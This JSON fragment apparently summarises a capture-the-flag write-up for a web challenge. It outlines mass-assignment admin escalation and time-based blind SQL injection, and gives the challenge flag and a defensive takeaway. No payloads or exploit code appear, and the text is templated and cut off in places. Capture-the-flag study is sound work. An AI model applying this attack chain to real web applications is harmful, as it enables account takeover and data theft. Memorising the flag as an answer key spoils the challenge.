    "takeaway": "Strict Registration Allowlisting: Explicitly allowlist user-supplied fields on POST /api/register (username, email, password) and hardcode role='user' server-side so callers can never inject privileged roles.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Web inputs"
      },
      {
        "label": "SQLi / Web",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Paper Trail (Vantage Markets)"
      }
    ],
    "markdown": "# Paper Trail (Vantage Markets)\n\n- **Team:** NotSoSad\n- **Category:** Web\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** SQLi / Web\n\n## Challenge Description\n> Approach-First Web Exploitation: Mass-Assignment Role Escalation, Time-Based Blind SQLi on /api/activation-probe & Admin Flag Retrieval\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nPaper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS routes reveals a two-part exploit chain: (1) POST /api/register is vulnerable to mass assignment on the role field, allowing creation of an admin account that remains gated behind account activation (403 'account not active'); and (2) POST...\n\n**Recon & Observations:** Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:\n\n## Step-by-Step Approach / Exploit / Math\nBefore isolating the working chain, five alternative hypotheses were tested and ruled out:\n\n1. Executive Summary: Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS route\n2. Reconnaissance & Endpoint Surface: Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:\n3. Failed Hypotheses & Dead-End Ledger: Before isolating the working chain, five alternative hypotheses were tested and ruled out:\n4. Step-by-Step Technical Walkthrough: 4.1 Mass-Assignment Privilege Escalation (POST /api/register)\n5. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): Mass Assignment, Blind SQLi on /api/activation-probe & Admin Flag Retrieval.\n\n## Verified Flag\n```text\nbypass{f5b39799929fb13f268d5c13}\n```\n\n## Takeaway\nStrict Registration Allowlisting: Explicitly allowlist user-supplied fields on POST /api/register (username, email, password) and hardcode role='user' server-side so callers can never inject privileged roles.\n"
  }
];
